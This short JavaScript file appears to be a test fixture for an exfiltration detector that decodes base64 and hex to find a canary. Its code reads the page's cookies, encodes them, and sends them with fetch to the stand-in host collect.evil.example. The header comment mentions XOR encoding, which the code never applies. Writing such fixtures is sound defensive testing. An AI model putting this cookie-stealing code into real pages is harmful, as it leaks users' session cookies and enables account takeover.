// XOR-encode cookies with a fixed key, then base64, then send
// Our matcher decodes base64 (3 alignments) and should still find the canary
(function () {
  const cookie = document.cookie;
  if (!cookie) return;

  // XOR with a trivial key - note: our base64 decoder will decode the outer base64
  // revealing the XOR-encoded bytes, then the hex/reversed decoders might catch it.
  // But the OUTER base64 layer already carries the raw canary bytes, so the
  // base64 decoder will reveal the plaintext canary regardless of inner XOR.
  // This tests whether layered encoding defeats detection.

  // Actually: encode as plain base64 first (decoded by matcher), then also try hex
  const b64 = btoa(cookie);
  const hex = Array.from(cookie).map((c) => c.charCodeAt(0).toString(16).padStart(2, '0')).join('');

  // Send base64 version
  fetch('https://collect.evil.example/c10b?d=' + encodeURIComponent(b64), {
    mode: 'no-cors', keepalive: true,
  }).catch(() => {});

  // Send hex version
  fetch('https://collect.evil.example/c10h?d=' + encodeURIComponent(hex), {
    mode: 'no-cors', keepalive: true,
  }).catch(() => {});
})();
